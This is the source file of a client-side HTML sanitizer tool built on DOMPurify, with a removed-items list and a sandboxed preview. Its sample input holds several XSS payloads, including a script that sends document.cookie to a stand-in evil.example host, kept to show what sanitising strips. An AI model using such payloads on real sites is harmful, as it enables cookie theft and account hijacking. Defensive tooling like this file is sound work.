"use client";

import { useDeferredValue, useEffect, useState } from "react";
import { ShieldAlert } from "lucide-react";
import { Badge } from "@/components/ui/display";
import { Switch } from "@/components/ui/primitives";
import { Pane, PaneGrid } from "../pane";
import { useToolInput } from "../tool-context";
import { SandboxFrame } from "./sandbox-frame";

const SAMPLE = `<h2>User comment</h2>
<p>Hello <b>world</b>! <a href="javascript:alert(1)">click</a></p>
<img src="x" onerror="alert('xss')">
<iframe src="https://evil.example"></iframe>
<p style="color:red" onmouseover="steal()">Styled text</p>
<script>fetch('https://evil.example?c=' + document.cookie)</script>
<svg><g onload="alert(2)"><circle r="10"/></g></svg>`;

interface Removed {
  type: "element" | "attribute";
  name: string;
  from?: string;
}

export default function HtmlSanitizerTool() {
  const [input, setInput] = useToolInput(SAMPLE);
  const deferred = useDeferredValue(input);
  const [keepStyle, setKeepStyle] = useState(true);
  const [allowSvg, setAllowSvg] = useState(true);
  const [result, setResult] = useState<{ html: string; removed: Removed[] }>({ html: "", removed: [] });

  useEffect(() => {
    let cancelled = false;
    void import("dompurify").then(({ default: DOMPurify }) => {
      if (cancelled) return;
      const html = DOMPurify.sanitize(deferred, {
        USE_PROFILES: { html: true, svg: allowSvg },
        FORBID_ATTR: keepStyle ? [] : ["style"],
      });
      const removed: Removed[] = (DOMPurify.removed as Array<{ element?: Element; attribute?: Attr; from?: Element }>).map((r) =>
        r.attribute ? { type: "attribute", name: r.attribute.name, from: r.from?.nodeName.toLowerCase() } : { type: "element", name: r.element?.nodeName.toLowerCase() ?? "unknown" },
      );
      setResult({ html, removed });
    });
    return () => {
      cancelled = true;
    };
  }, [deferred, keepStyle, allowSvg]);

  return (
    <div className="space-y-4">
      <div className="flex flex-wrap items-center gap-x-5 gap-y-2 rounded-xl border border-border bg-surface px-4 py-3 shadow-xs">
        <label className="flex items-center gap-2 text-[13px]">
          <Switch checked={keepStyle} onCheckedChange={setKeepStyle} /> Keep inline styles
        </label>
        <label className="flex items-center gap-2 text-[13px]">
          <Switch checked={allowSvg} onCheckedChange={setAllowSvg} /> Allow SVG
        </label>
        <span className="ml-auto text-xs text-muted-foreground">Powered by DOMPurify, running locally</span>
      </div>
      <PaneGrid className="lg:h-[22rem]">
        <Pane id="hs-input" label="Untrusted HTML" value={input} onChange={setInput} language="html" onSample={() => setInput(SAMPLE)} onClear={() => setInput("")} />
        <Pane id="hs-output" label="Sanitized HTML" value={result.html} language="html" readOnly copy download={{ filename: "sanitized", format: "html" }} />
      </PaneGrid>
      <div className="grid gap-4 lg:grid-cols-2">
        <section className="overflow-hidden rounded-xl border border-border bg-surface shadow-xs" aria-labelledby="hs-removed">
          <h2 id="hs-removed" className="flex items-center gap-2 border-b border-border px-4 py-2.5 text-[13px] font-semibold">
            <ShieldAlert className="size-4 text-warning" aria-hidden /> Removed ({result.removed.length})
          </h2>
          {result.removed.length === 0 ? (
            <p className="px-4 py-4 text-sm text-muted-foreground">Nothing was removed.</p>
          ) : (
            <ul className="scrollbar-thin max-h-72 divide-y divide-border overflow-auto text-[13px]">
              {result.removed.map((r, i) => (
                <li key={i} className="flex items-center gap-2 px-4 py-2">
                  <Badge tone={r.type === "element" ? "destructive" : "warning"}>{r.type}</Badge>
                  <code className="font-mono">{r.type === "attribute" ? `${r.name}` : `<${r.name}>`}</code>
                  {r.from && <span className="text-xs text-muted-foreground">on &lt;{r.from}&gt;</span>}
                </li>
              ))}
            </ul>
          )}
        </section>
        <section className="flex min-h-72 flex-col overflow-hidden rounded-xl border border-border bg-surface shadow-xs" aria-label="Sanitized preview">
          <h2 className="border-b border-border px-4 py-2.5 text-[13px] font-semibold">Preview (sandboxed)</h2>
          <div className="min-h-0 flex-1">
            <SandboxFrame html={result.html} title="Sanitized HTML preview" />
          </div>
        </section>
      </div>
      <p className="text-xs text-muted-foreground text-pretty">
        Formatting changes how markup looks; sanitising removes what can execute. Client-side sanitising is useful for previews, but applications must also encode output and sanitise on the server, and use a Content Security Policy.
      </p>
    </div>
  );
}
